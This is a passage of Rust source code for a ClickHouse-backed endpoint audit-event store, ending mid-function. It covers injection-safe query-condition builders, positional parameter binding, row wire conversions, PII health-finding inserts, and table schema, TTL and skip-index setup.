    /// Honored by the event query, the total count, AND the count-by-dimension
    /// rollups so the whole view stays consistent when diagnostics are hidden.
    pub exclude_kinds: Option<Vec<String>>,
}

/// Emit a `kind NOT IN ('a','b')` predicate from a validated kind list.
/// Each entry passes `ch_string_safe` (rejects `'` / `\`); returns `None`
/// when the list is empty/absent so no clause is added.
fn exclude_kinds_clause(exclude: &Option<Vec<String>>) -> Result<Option<String>, AgentumError> {
    let Some(kinds) = exclude.as_ref().filter(|k| !k.is_empty()) else {
        return Ok(None);
    };
    let mut quoted = Vec::with_capacity(kinds.len());
    for k in kinds {
        if !ch_string_safe(k) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid exclude kind: {k}"
            )));
        }
        quoted.push(format!("'{k}'"));
    }
    Ok(Some(format!("kind NOT IN ({})", quoted.join(", "))))
}

/// Build the `WHERE` conditions for [`ClickHouseAuditStore::query_endpoint_events`],
/// in the exact order they are AND-ed together. Pure (no network) so the
/// predicate ordering and injection posture are unit-testable.
///
/// Ordering contract: tenant / device / agent / kind / time
/// **first**, body-search predicates **last** — so the `bf_body_token` /
/// `bf_body_ngram` skip indexes only ever prune granules *within* the
/// already tenant- and time-scoped partition set, never a global body
/// scan. `tenant_id`/`device_id`/`agent_id` emit a positional `?`
/// (clickhouse-crate value bind — injection-safe by construction);
/// `kind` is inlined behind `ch_string_safe` (rejects `'` and `\`); the
/// body args also emit a `?` placeholder and are value-bound by the
/// caller, so raw user input is never interpolated into the SQL string.
fn build_endpoint_event_conditions(
    filter: &EndpointEventFilter,
) -> Result<Vec<String>, AgentumError> {
    let mut conditions: Vec<String> = Vec::new();
    if filter.tenant_id.is_some() {
        conditions.push("tenant_id = ?".to_string());
    }
    if filter.device_id.is_some() {
        conditions.push("device_id = ?".to_string());
    }
    if filter.agent_id.is_some() {
        conditions.push("agent_id = ?".to_string());
    } else if let Some(ids) = filter.agent_ids.as_ref() {
        // Per-agent allowlist (1:1 project→agent projection).
        // Precedence: the single-agent `agent_id` shortcut wins when both
        // are set (handler intersected the explicit `?agent_id=` against
        // the allowlist already). When `agent_ids` is `Some(empty)` the
        // handler short-circuits at the route — it should never reach
        // here — but we still emit `1 = 0` defensively so a programming
        // mistake produces an empty result, not a tenant-wide leak.
        if ids.is_empty() {
            conditions.push("1 = 0".to_string());
        } else {
            let placeholders: Vec<&str> = ids.iter().map(|_| "?").collect();
            conditions.push(format!("agent_id IN ({})", placeholders.join(", ")));
        }
    }
    // workspace_id / project_id come after the agent predicates
    // but before kind/time so the bind order in `query_endpoint_events`
    // stays straight-line readable: tenant, device, agent(s),
    // workspace_id, project_id, then kind/time/body. Both columns are
    // `Nullable(UUID)` (ALTER block at `:4773-4774`); a `?` bind of the
    // wrapped `uuid::Uuid` matches the column type and excludes NULLs
    // automatically.
    if filter.workspace_id.is_some() {
        conditions.push("workspace_id = ?".to_string());
    }
    if filter.project_id.is_some() {
        conditions.push("project_id = ?".to_string());
    }
    if let Some(k) = &filter.kind {
        if !ch_string_safe(k) {
            return Err(AgentumError::AuditQuery(format!("invalid kind: {k}")));
        }
        conditions.push(format!("kind = '{k}'"));
    }
    if let Some(clause) = exclude_kinds_clause(&filter.exclude_kinds)? {
        conditions.push(clause);
    }
    // R57 — severity is inlined (no positional `?`) behind the same
    // `ch_string_safe` guard as `kind`, immediately after `kind` and
    // before the time predicates. Because it emits no `?` placeholder it
    // does NOT shift the positional bind order in `query_endpoint_events`.
    if let Some(s) = &filter.severity {
        if !ch_string_safe(s) {
            return Err(AgentumError::AuditQuery(format!("invalid severity: {s}")));
        }
        conditions.push(format!("severity = '{s}'"));
    }
    // DateTime64(6, 'UTC') accepts a numeric microsecond literal directly.
    conditions.push(format!(
        "occurred_at >= fromUnixTimestamp64Micro({})",
        filter.from.timestamp_micros()
    ));
    conditions.push(format!(
        "occurred_at <= fromUnixTimestamp64Micro({})",
        filter.to.timestamp_micros()
    ));
    // Body search — ALWAYS appended AFTER the tenant/device/time
    // predicates above. `assumeNotNull` keeps the Nullable(String)
    // column working with the token/position functions; rows whose
    // `body_redacted` is NULL are excluded by the predicate being false.
    if filter.body_contains.is_some() {
        conditions.push("hasTokenCaseInsensitive(assumeNotNull(body_redacted), ?)".to_string());
    }
    if filter.body_substr.is_some() {
        conditions.push("positionCaseInsensitive(assumeNotNull(body_redacted), ?) > 0".to_string());
    }
    // `payload` is a non-nullable String, so no `assumeNotNull` needed.
    // Emitted LAST (after the body predicates) — keep this position in
    // sync with the bind order in `bind_endpoint_event_filter`.
    if filter.payload_substr.is_some() {
        conditions.push("positionCaseInsensitive(payload, ?) > 0".to_string());
    }
    Ok(conditions)
}

/// Bind the positional `?` placeholders emitted by
/// [`build_endpoint_event_conditions`], in the **exact same order** the
/// WHERE clause emits them: `tenant_id`, `device_id`, `agent_id` (or each
/// `agent_ids` entry), `workspace_id`, `project_id`, then `body_contains`,
/// `body_substr`. `kind` / `severity` / the time predicates are inlined in
/// the builder and contribute NO `?`, so they're absent here.
///
/// Centralising the bind sequence keeps `query_endpoint_events` and
/// `count_endpoint_events` from drifting — the positional-bind footgun
/// the file comments repeatedly call out (R57). Any new predicate that
/// emits a `?` MUST be appended here in the same relative position as its
/// WHERE clause.
fn bind_endpoint_event_filter(
    mut q: clickhouse::query::Query,
    filter: &EndpointEventFilter,
) -> clickhouse::query::Query {
    if let Some(t) = filter.tenant_id {
        q = q.bind(t);
    }
    if let Some(d) = filter.device_id {
        q = q.bind(d);
    }
    if let Some(a) = filter.agent_id {
        q = q.bind(a);
    } else if let Some(ids) = filter.agent_ids.as_ref() {
        // WS-36 — bind each allowlist member as its own positional `?`.
        // The builder emits no `?` for the empty (`1 = 0`) branch, so no
        // bind is emitted here for that case.
        for id in ids {
            let parsed = match uuid::Uuid::parse_str(id) {
                Ok(u) => u,
                Err(_) => {
                    // Mirror `coerce_uuid` from `endpoint_logs.rs`: map
                    // non-UUID strings to a deterministic v5 under the
                    // same namespace the ingest path uses so the allowlist
                    // compares apples-to-apples with persisted rows.
                    const NS: uuid::Uuid =
                        uuid::Uuid::from_u128(0xa9c6_2c6a_2db4_4d1f_a3a3_5d2c_3f78_4b1f);
                    uuid::Uuid::new_v5(&NS, id.as_bytes())
                }
            };
            q = q.bind(parsed);
        }
    }
    if let Some(w) = filter.workspace_id {
        q = q.bind(w);
    }
    if let Some(p) = filter.project_id {
        q = q.bind(p);
    }
    // Body args LAST — matching the `?` placeholder order.
    if let Some(bc) = &filter.body_contains {
        q = q.bind(bc.as_str());
    }
    if let Some(bs) = &filter.body_substr {
        q = q.bind(bs.as_str());
    }
    // `payload_substr` LAST — same relative position as its WHERE clause.
    if let Some(ps) = &filter.payload_substr {
        q = q.bind(ps.as_str());
    }
    q
}

/// R57 — scope+time-only WHERE conditions for the count-by-dimension
/// rollups. Emits ONLY the `tenant_id` / `device_id` / `agent(s)` /
/// `workspace_id` / `project_id` scope predicates plus the `from`..`to`
/// time bound — deliberately excluding `kind`, `severity`, and the body
/// predicates so the GROUP BY counts the whole window's distribution
/// (the dimension being counted is never pre-filtered by itself).
///
/// The positional `?` binds for these scope predicates are a strict
/// prefix of [`bind_endpoint_event_filter`]'s sequence (tenant, device,
/// agent(s), workspace, project) — and since the count-by filter carries
/// `body_contains = None` / `body_substr = None`, that helper binds
/// exactly this prefix and nothing more.
fn build_endpoint_scope_conditions(filter: &EndpointEventFilter) -> Vec<String> {
    let mut conditions: Vec<String> = Vec::new();
    if filter.tenant_id.is_some() {
        conditions.push("tenant_id = ?".to_string());
    }
    if filter.device_id.is_some() {
        conditions.push("device_id = ?".to_string());
    }
    if filter.agent_id.is_some() {
        conditions.push("agent_id = ?".to_string());
    } else if let Some(ids) = filter.agent_ids.as_ref() {
        if ids.is_empty() {
            conditions.push("1 = 0".to_string());
        } else {
            let placeholders: Vec<&str> = ids.iter().map(|_| "?").collect();
            conditions.push(format!("agent_id IN ({})", placeholders.join(", ")));
        }
    }
    if filter.workspace_id.is_some() {
        conditions.push("workspace_id = ?".to_string());
    }
    if filter.project_id.is_some() {
        conditions.push("project_id = ?".to_string());
    }
    conditions.push(format!(
        "occurred_at >= fromUnixTimestamp64Micro({})",
        filter.from.timestamp_micros()
    ));
    conditions.push(format!(
        "occurred_at <= fromUnixTimestamp64Micro({})",
        filter.to.timestamp_micros()
    ));
    // Honor `exclude_kinds` in the count-by-dimension rollups too, so hiding
    // diagnostics keeps the counts strip consistent with the list. Invalid
    // entries are dropped here (defence-in-depth — the event-query builder
    // returns a hard error for them, so a bad value never reaches storage).
    if let Ok(Some(clause)) = exclude_kinds_clause(&filter.exclude_kinds) {
        conditions.push(clause);
    }
    conditions
}

/// One row of the durable `endpoint_audit_events` table. Public so callers can
/// build a batch (route layer maps central segment events into rows). The
/// `payload` column carries the original `agentum_audit::endpoint::AuditEvent`
/// JSON so future schema changes on typed columns do not lose the original.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EndpointAuditRow {
    pub tenant_id: uuid::Uuid,
    /// Workspace owning this event, resolved server-side via the
    /// `AgentResolver` keyed on `agent_id`. `None` for un-onboarded
    /// agents or historical rows. UUID (not String) because this table's
    /// surrounding columns are all `UUID`.
    pub workspace_id: Option<uuid::Uuid>,
    /// Project owning this event, resolved alongside
    /// `workspace_id`. Same null-semantics.
    pub project_id: Option<uuid::Uuid>,
    pub fleet_id: Option<uuid::Uuid>,
    pub device_id: uuid::Uuid,
    pub agent_id: uuid::Uuid,
    pub event_id: uuid::Uuid,
    pub occurred_at: DateTime<Utc>,
    pub received_at: DateTime<Utc>,
    pub kind: String,
    pub severity: String,
    pub payload: String,
    pub body_redacted: Option<String>,
    pub pii_kinds: Vec<String>,
    pub segment_id: uuid::Uuid,
    pub tenant_tier: String,
    pub severity_band: String,
    pub health_state: String,
    pub anomaly_kind: String,
}

/// Wire representation of [`EndpointAuditRow`] for the `clickhouse` crate.
/// `DateTime64(6, 'UTC')` is encoded as `i64` microseconds in RowBinary;
/// keep the on-the-wire fields aligned with that contract.
#[derive(clickhouse::Row, serde::Serialize, serde::Deserialize)]
struct EndpointAuditRowWire {
    #[serde(with = "clickhouse::serde::uuid")]
    tenant_id: uuid::Uuid,
    /// `Nullable(UUID)`. The `clickhouse::serde::uuid::option`
    /// helper encodes `None` as SQL NULL and `Some(u)` as the on-wire
    /// 16-byte UUID, matching the column type added in
    /// `ensure_endpoint_audit_schema()`.
    #[serde(with = "clickhouse::serde::uuid::option")]
    workspace_id: Option<uuid::Uuid>,
    #[serde(with = "clickhouse::serde::uuid::option")]
    project_id: Option<uuid::Uuid>,
    #[serde(with = "clickhouse::serde::uuid::option")]
    fleet_id: Option<uuid::Uuid>,
    #[serde(with = "clickhouse::serde::uuid")]
    device_id: uuid::Uuid,
    #[serde(with = "clickhouse::serde::uuid")]
    agent_id: uuid::Uuid,
    #[serde(with = "clickhouse::serde::uuid")]
    event_id: uuid::Uuid,
    /// Microseconds since UNIX epoch. ClickHouse `DateTime64(6, 'UTC')`.
    occurred_at: i64,
    /// Microseconds since UNIX epoch. ClickHouse `DateTime64(6, 'UTC')`.
    received_at: i64,
    kind: String,
    severity: String,
    payload: String,
    body_redacted: Option<String>,
    pii_kinds: Vec<String>,
    #[serde(with = "clickhouse::serde::uuid")]
    segment_id: uuid::Uuid,
    tenant_tier: String,
    severity_band: String,
    health_state: String,
    anomaly_kind: String,
}

fn datetime_to_micros(dt: DateTime<Utc>) -> i64 {
    // `timestamp_micros` saturates at i64 bounds; safe well past 2262.
    dt.timestamp_micros()
}

fn datetime_from_micros(micros: i64) -> DateTime<Utc> {
    DateTime::<Utc>::from_timestamp_micros(micros)
        .unwrap_or_else(|| DateTime::<Utc>::from_timestamp(0, 0).unwrap_or_default())
}

impl From<&EndpointAuditRow> for EndpointAuditRowWire {
    fn from(r: &EndpointAuditRow) -> Self {
        Self {
            tenant_id: r.tenant_id,
            // Pass through Option<Uuid>; serde adapter handles
            // None → NULL.
            workspace_id: r.workspace_id,
            project_id: r.project_id,
            fleet_id: r.fleet_id,
            device_id: r.device_id,
            agent_id: r.agent_id,
            event_id: r.event_id,
            occurred_at: datetime_to_micros(r.occurred_at),
            received_at: datetime_to_micros(r.received_at),
            kind: r.kind.clone(),
            severity: r.severity.clone(),
            payload: r.payload.clone(),
            body_redacted: r.body_redacted.clone(),
            pii_kinds: r.pii_kinds.clone(),
            segment_id: r.segment_id,
            tenant_tier: r.tenant_tier.clone(),
            severity_band: r.severity_band.clone(),
            health_state: r.health_state.clone(),
            anomaly_kind: r.anomaly_kind.clone(),
        }
    }
}

impl From<EndpointAuditRowWire> for EndpointAuditRow {
    fn from(w: EndpointAuditRowWire) -> Self {
        Self {
            tenant_id: w.tenant_id,
            // Passthrough; NULL on the wire decodes to None.
            workspace_id: w.workspace_id,
            project_id: w.project_id,
            fleet_id: w.fleet_id,
            device_id: w.device_id,
            agent_id: w.agent_id,
            event_id: w.event_id,
            occurred_at: datetime_from_micros(w.occurred_at),
            received_at: datetime_from_micros(w.received_at),
            kind: w.kind,
            severity: w.severity,
            payload: w.payload,
            body_redacted: w.body_redacted,
            pii_kinds: w.pii_kinds,
            segment_id: w.segment_id,
            tenant_tier: w.tenant_tier,
            severity_band: w.severity_band,
            health_state: w.health_state,
            anomaly_kind: w.anomaly_kind,
        }
    }
}

/// Y07 — one row written to the `pii_health_findings` ClickHouse table by
/// the server-side redaction-health sampler. Carries the JSON path of the
/// offending field, the canonical pattern id (matches the YAML id in
/// `pii-patterns/default.yaml`), and a masked token derived from the match
/// for operator triage.
///
/// OPEN-07 — `sample_token` is a masked token (`"<8-hex>/<len>c"`), NOT
/// raw PII (`pii.md` rule 7). The ClickHouse table TTL is 30 days.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PiiHealthFinding {
    pub tenant_id: String,
    pub agent_id: String,
    /// `event_id` of the source `audit_events` row, as a string (the
    /// audit_events column is `String`, not `UUID`).
    pub event_id: String,
    /// Pattern id from `pii-patterns/default.yaml` — e.g. `email`,
    /// `ssn_us`, `aws_access_key_id`. Y01 is the canonical source.
    pub pattern_id: String,
    /// JSON path inside the pre-sanitize detail (e.g. `detail.args.body`,
    /// `detail.messages[1]`).
    pub field_path: String,
    /// Masked token `"<8-hex>/<len>c"` — no raw PII (OPEN-07). See
    /// `agentum_dlp::HealthFinding::sample_token`.
    pub sample_token: String,
    /// Severity string (`low` / `medium` / `high` / `critical`).
    pub severity: String,
    /// Y06 fingerprint from the offending event, when known. Allows
    /// correlating findings spikes with PII-key rotation epochs.
    pub sdk_pii_key_id: Option<String>,
}

/// Wire row for the `pii_health_findings` ClickHouse table.
///
/// Field order matches the CREATE TABLE column order in
/// [`ClickHouseAuditStore::ensure_schema`] one-for-one (the `clickhouse
/// 0.11` `Row` derive uses RowBinary, which is positional). The
/// defaulted-by-DDL columns (`finding_id`, `ts`) are populated here
/// from Rust-side `Uuid::new_v4()` / `Utc::now()` so the wire
/// shape is fully self-contained.
#[derive(clickhouse::Row, serde::Serialize, serde::Deserialize)]
struct PiiHealthFindingWire {
    #[serde(with = "clickhouse::serde::uuid")]
    finding_id: Uuid,
    /// Unix seconds (ClickHouse `DateTime` decodes from `u32`). The 2106-cliff
    /// widening (OPEN-38) is deferred — `ts` is an ORDER BY key + TTL-referenced
    /// and cannot be widened at runtime.
    ts: u32,
    tenant_id: String,
    agent_id: String,
    event_id: String,
    pattern_id: String,
    field_path: String,
    sample_token: String,
    severity: String,
    sdk_pii_key_id: Option<String>,
}

impl From<&PiiHealthFinding> for PiiHealthFindingWire {
    fn from(f: &PiiHealthFinding) -> Self {
        // `ts` is ClickHouse `DateTime` (32-bit unix seconds) — overflows in
        // 2106, same deferred contract as `audit_events.ts` (OPEN-38).
        // Saturating cast keeps the row well-formed for any plausible runtime
        // clock.
        let now_secs = Utc::now().timestamp().clamp(0, u32::MAX as i64) as u32;
        Self {
            finding_id: Uuid::new_v4(),
            ts: now_secs,
            tenant_id: f.tenant_id.clone(),
            agent_id: f.agent_id.clone(),
            event_id: f.event_id.clone(),
            pattern_id: f.pattern_id.clone(),
            field_path: f.field_path.clone(),
            sample_token: f.sample_token.clone(),
            severity: f.severity.clone(),
            sdk_pii_key_id: f.sdk_pii_key_id.clone(),
        }
    }
}

impl ClickHouseAuditStore {
    /// Y07 — insert a single redaction-health finding produced by the
    /// server-side sampler. INSERT uses the columnar `clickhouse::Row`
    /// path so the wire shape stays aligned with the table DDL in
    /// [`Self::ensure_schema`].
    ///
    /// Called from a spawned task off the audit-ingest hot path; errors
    /// bubble up so the caller can log + metric, but failure here does
    /// NOT fail the original ingest.
    pub async fn insert_pii_health_finding(
        &self,
        finding: PiiHealthFinding,
    ) -> Result<(), AgentumError> {
        let mut insert = self
            .client
            .insert("pii_health_findings")
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        let wire = PiiHealthFindingWire::from(&finding);
        insert
            .write(&wire)
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        insert
            .end()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        Ok(())
    }
}

/// Durable storage backend for endpoint audit events. Implemented by
/// [`ClickHouseAuditStore`] in production; the route layer takes the trait
/// object so test doubles can swap in failure / spy implementations
/// without spinning up real ClickHouse.
#[async_trait]
pub trait EndpointDurableStore: Send + Sync {
    /// Insert a batch of pre-shaped rows. Errors are surfaced to the caller
    /// so the route layer can record a metric / log without 500ing the
    /// device — the in-memory ring is the fallback hot cache.
    async fn insert_endpoint_batch(&self, rows: &[EndpointAuditRow]) -> Result<(), AgentumError>;

    /// Query the durable store. Used as the GET fallback when the ring
    /// can't satisfy the request (window older than the ring's tail).
    async fn query_endpoint_events(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<EndpointAuditRow>, AgentumError>;

    /// R57 — total matching-row count for the SAME `WHERE` conditions as
    /// [`Self::query_endpoint_events`], with NO `LIMIT`/`OFFSET`. Powers a
    /// real `total` on the paginated audit envelope (replacing the old
    /// `rows.len()` page-size stand-in). Run concurrently with the query.
    async fn count_endpoint_events(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<u64, AgentumError>;

    /// R57 — counts grouped by `kind` over the same scope + time window
    /// (`tenant_id` / optional device / agent / workspace / project, and
    /// `from`..`to`). Drives the `by_kind` map of the audit-counts
    /// overview. `kind`/`severity`/`offset`/body predicates on the filter
    /// are ignored — the count-by methods intentionally count the *whole*
    /// window so the overview shows the distribution to drill from.
    async fn count_endpoint_events_by_kind(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<(String, u64)>, AgentumError>;

    /// R57 — counts grouped by `severity` over the same scope + window.
    /// Drives the `by_severity` map. Same "count the whole window"
    /// semantics as [`Self::count_endpoint_events_by_kind`].
    async fn count_endpoint_events_by_severity(
        &self,
        filter: &EndpointEventFilter,
    ) -> Result<Vec<(String, u64)>, AgentumError>;
}

impl ClickHouseAuditStore {
    /// Create the `endpoint_audit_events` table if it does not exist. Schema
    /// matches `crates/agentum-audit/migrations/clickhouse/0008_endpoint_audit_events.sql`.
    /// Idempotent — safe to call on every startup.
    pub async fn ensure_endpoint_audit_schema(&self) -> Result<(), AgentumError> {
        self.client
            .query(
                "CREATE TABLE IF NOT EXISTS endpoint_audit_events (
                    tenant_id      UUID,
                    device_id      UUID,
                    agent_id       UUID,
                    event_id       UUID,
                    occurred_at    DateTime64(6, 'UTC'),
                    received_at    DateTime64(6, 'UTC'),
                    kind           LowCardinality(String),
                    severity       LowCardinality(String),
                    payload        String CODEC(ZSTD(3)),
                    body_redacted  Nullable(String) CODEC(ZSTD(3)),
                    pii_kinds      Array(LowCardinality(String)),
                    segment_id     UUID,
                    tenant_tier    LowCardinality(String),
                    INDEX bf_kind kind TYPE bloom_filter GRANULARITY 1,
                    INDEX bf_pii  pii_kinds TYPE bloom_filter GRANULARITY 1
                ) ENGINE = MergeTree
                  PARTITION BY toYYYYMM(occurred_at)
                  ORDER BY (tenant_id, device_id, occurred_at, event_id)",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Workspace/project scope columns. Applied immediately after
        // CREATE (not at the tail of this function) so the scope columns are
        // guaranteed even if a later, fragile DDL step (TTL/index) errors out.
        // `Nullable(UUID)` matches the existing `tenant_id`/`device_id`/
        // `agent_id` columns. `.ok()` — idempotent against already-applied
        // and table-not-yet-created cases.
        for alter in [
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS workspace_id Nullable(UUID) AFTER tenant_id",
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS project_id Nullable(UUID) AFTER workspace_id",
        ] {
            self.client.query(alter).execute().await.ok();
        }

        for alter in [
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS fleet_id Nullable(UUID) AFTER project_id",
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS severity_band LowCardinality(String) DEFAULT ''",
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS health_state LowCardinality(String) DEFAULT ''",
            "ALTER TABLE endpoint_audit_events ADD COLUMN IF NOT EXISTS anomaly_kind LowCardinality(String) DEFAULT ''",
            "ALTER TABLE endpoint_audit_events ADD INDEX IF NOT EXISTS bf_fleet (fleet_id) TYPE bloom_filter GRANULARITY 1",
        ] {
            self.client.query(alter).execute().await.ok();
        }

        // WS-MC-06 — bloom_filter skip-index on `project_id` so the
        // mode-switched read route (WS-MC-08) can prune blocks on a
        // project-scoped filter (`WHERE project_id = $1`) without
        // walking every block that matches the tenant/time slice (the
        // table's ORDER BY prefix is `tenant_id, device_id, occurred_at,
        // event_id` — `project_id` is NOT in the prefix and would
        // otherwise full-scan within a tenant).
        //
        // `bloom_filter` (unlike `tokenbf_v1` / `ngrambf_v1`)
        // accepts `Nullable(UUID)` directly, so no `assumeNotNull(...)`
        // wrap is needed here. The read path queries `project_id = ?`
        // (Nullable-equality), which matches the index expression
        // exactly — required for ClickHouse skip-index pruning.
        //
        // Idempotent (`IF NOT EXISTS`); errors swallowed so an in-flight
        // mutation or a permission quirk never blocks audit-store boot.
        self.client
            .query(
                "ALTER TABLE endpoint_audit_events \
                 ADD INDEX IF NOT EXISTS bf_project project_id \
                 TYPE bloom_filter GRANULARITY 1",
            )
            .execute()
            .await
            .ok();

        // Per-tier TTL — applied separately so existing tables pick it up
        // on a forward-only run. ClickHouse evaluates the WHERE clause at
        // merge time; rows without a recognised tier are kept indefinitely
        // (intentional safety: a misconfigured row is never auto-deleted).
        //
        // `occurred_at` is `DateTime64(6)`; ClickHouse TTL expressions must
        // resolve to `Date`/`DateTime` (Code 450 BAD_TTL_EXPRESSION otherwise),
        // so wrap it in `toDateTime()` — the sub-second precision is irrelevant
        // for a day-granularity retention window.
        self.client
            .query(
                "ALTER TABLE endpoint_audit_events MODIFY TTL \
                    toDateTime(occurred_at) + INTERVAL 30  DAY DELETE WHERE tenant_tier = 'free', \
                    toDateTime(occurred_at) + INTERVAL 365 DAY DELETE WHERE tenant_tier IN ('paid','enterprise')",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Body-search skip indexes. Idempotent
        // (`IF NOT EXISTS`); follows the same propagate-on-error style as
        // the `ADD COLUMN` / TTL statements above so a real DDL failure
        // surfaces at boot rather than silently degrading search.
        //
        // The indexed expression is `assumeNotNull(body_redacted)` (not
        // `body_redacted` directly) for two reasons:
        //   1. ClickHouse rejects token/ngram bloom-filter indexes on
        //      `Nullable(String)` — they require `String` / `FixedString` /
        //      `LowCardinality(...)` / `Array(...)`. `assumeNotNull` yields
        //      a non-Nullable `String` view that satisfies the type rule.
        //   2. Skip indexes prune only when the indexed expression matches
        //      the predicate expression *exactly*. The read-side queries
        //      already use `assumeNotNull(body_redacted)` (see
        //      `hasTokenCaseInsensitive` / `positionCaseInsensitive` call
        //      sites above) — aligning the index expression here is what
        //      lets the bloom filter actually prune at query time.
        //
        //   - tokenbf_v1(32768, 3, 0): one 32 KiB bloom filter per
        //     GRANULARITY-4 block, 3 hash functions, seed 0 — drives
        //     `hasTokenCaseInsensitive(assumeNotNull(body_redacted), ?)`.
        //   - ngrambf_v1(4, 65536, 3, 0): 4-gram bloom (64 KiB / 3 hashes)
        //     — drives
        //     `positionCaseInsensitive(assumeNotNull(body_redacted), ?) > 0`.
        // Conservative params (nothing operator-tunable in v1).
        self.client
            .query(
                "ALTER TABLE endpoint_audit_events \
                 ADD INDEX IF NOT EXISTS bf_body_token assumeNotNull(body_redacted) \
                 TYPE tokenbf_v1(32768, 3, 0) GRANULARITY 4",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;
        self.client
            .query(
                "ALTER TABLE endpoint_audit_events \
                 ADD INDEX IF NOT EXISTS bf_body_ngram assumeNotNull(body_redacted) \
                 TYPE ngrambf_v1(4, 65536, 3, 0) GRANULARITY 4",
            )
            .execute()
            .await
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        // Guarded one-shot `MATERIALIZE INDEX` for pre-existing rows.
        // `ADD INDEX` only covers parts written *after* it; existing
        // parts must be materialized once. This is a heavy mutation, so
        // it must NOT re-trigger on every boot. Sentinel: ask
        // `system.data_skipping_indices` whether the index already has
        // marks materialized on disk (`data_compressed_bytes > 0` once
        // any part has been rewritten). Only when nothing is materialized
        // do we kick the (async, server-side) mutation. Errors are
        // swallowed (`.ok()`): an in-flight mutation or a permission
        // quirk must not fail audit-store startup — the index still
        // covers all new rows, and the materialize is retried next boot
        // while the sentinel reports "not yet materialized".
        for idx in ["bf_body_token", "bf_body_ngram"] {
            let materialized: Option<u8> = self
                .client
                .query(
                    "SELECT 1 FROM system.data_skipping_indices \
                     WHERE table = 'endpoint_audit_events' AND name = ? \
                       AND data_compressed_bytes > 0 LIMIT 1",
                )
                .bind(idx)
                .fetch_optional::<u8>()
                .await
                .ok()
                .flatten();
            if materialized.is_none() {
                // ch_string_safe: `idx` is an in-crate string literal,
                // never user input — but keep the same guard posture as
                // the rest of this file's DDL builders.
                if !ch_string_safe(idx) {
                    continue;
                }
                self.client
                    .query(&format!(
                        "ALTER TABLE endpoint_audit_events MATERIALIZE INDEX {idx}"
                    ))
                    .execute()
                    .await
                    .ok();
            }
        }

        // R42 Phase 1 — endpoint agent identity + lineage columns.
        // Additive, idempotent (`IF NOT EXISTS`). `exec_path` and
        // `parent_launcher` are LowCardinality(String) — they repeat
        // heavily across rows on a given device (same binary path /
        // same launcher every event). `exec_hash` is the BLAKE3 of
        // the executable bytes and is too entropic for LowCardinality.
        // `process_lineage` is a serialized chain (compressed) used
        // for forensic queries; ZSTD(3) matches the `payload` column.
        // `.ok()` matches the WS-14 scope-column posture above —
        // never block audit-store boot on an ADD COLUMN race.
        self.client
            .query(
                "ALTER TABLE endpoint_audit_events \
                   ADD COLUMN IF NOT EXISTS exec_path LowCardinality(String) DEFAULT '', \
                   ADD COLUMN IF NOT EXISTS exec_hash String DEFAULT '', \
                   ADD COLUMN IF NOT EXISTS parent_launcher LowCardinality(String) DEFAULT '', \
                   ADD COLUMN IF NOT EXISTS process_lineage String CODEC(ZSTD(3)) DEFAULT ''",
            )
            .execute()
            .await
            .ok();

        Ok(())
    }
}

#[async_trait]
impl EndpointDurableStore for ClickHouseAuditStore {
    async fn insert_endpoint_batch(&self, rows: &[EndpointAuditRow]) -> Result<(), AgentumError> {
        if rows.is_empty() {
            return Ok(());
        }

        // Two-tier scope resolution.
        //
        // 1. Device-keyed (preferred): the endpoint plane's
        //    authoritative source — a device row binds 1:1 to a
        //    project regardless of which agent emitted the event
        //    (relevant once multi-agent-per-device lands).
        // 2. Agent-keyed fallback: catches legit rows during the
        //    post-enrol cache-warm window where DeviceResolver hasn't
        //    pulled the row from Postgres yet, plus
        //    in-flight events. Strictly informational — does NOT use
        //    a device→project link, only the agent's project.
        // 3. Quarantine: both miss → row writes with NULL scope
        //    columns and a WARN log surfaces the count. Never drop
        //    the row, never 5xx the device — the audit pipeline is
        //    fail-OPEN on the data plane.
        let by_device = self.resolve_endpoint_scopes_by_device(rows).await;
        let by_agent = self.resolve_scopes_for_endpoint_rows(rows).await;

        // Resolve device_id → fleet_id for this batch (fail-soft: missing → None).
        // The resolver is uncached and tolerant of Postgres errors — unfleeted is
        // a legitimate state, so a miss simply leaves `fleet_id = NULL` and the
        // Project-scope rollup folds the row into the "Individual devices" bucket.
        let device_ids: Vec<uuid::Uuid> = rows.iter().map(|r| r.device_id).collect();
        let fleet_map = self
            .device_resolver
            .resolve_fleet_ids_for_devices(&device_ids)
            .await;

        let mut insert = self
            .client
            .insert("endpoint_audit_events")
            .map_err(|e| AgentumError::AuditQuery(e.to_string()))?;

        let mut quarantined: u64 = 0;
        for r in rows {
            let mut wire = EndpointAuditRowWire::from(r);
            // The resolver chain is the ONLY authoritative source for
            // `workspace_id` / `project_id` on endpoint audit rows.
            // Discard any caller-supplied scope — `EndpointAuditRow`
            // is a forgery surface.
            wire.workspace_id = None;
            wire.project_id = None;

            // Endpoint-plane risk-rollup denormalizations (resolved
            // server-side; caller-supplied values on the row are ignored).
            // `fleet_id` from the batch resolver (None = unfleeted);
            // `health_state` derived from the `shield_state` payload.
            wire.fleet_id = fleet_map.get(&r.device_id).copied().flatten();
            wire.health_state = health_state_for_row(r).to_string();

            // Prefer device-keyed scope. Defensive cross-tenant
            // guard: a resolver returning a scope whose `tenant_id`
            // differs from the row's `tenant_id` would silently
            // misattribute the row. Skip the projection and leave
            // NULL — mirrors the "cross-tenant precedes
            // kind check" pattern.
            let row_tenant_str = r.tenant_id.to_string();
            if let Some(Some(scope)) = by_device.get(&r.device_id) {
                if scope.tenant_id == row_tenant_str {
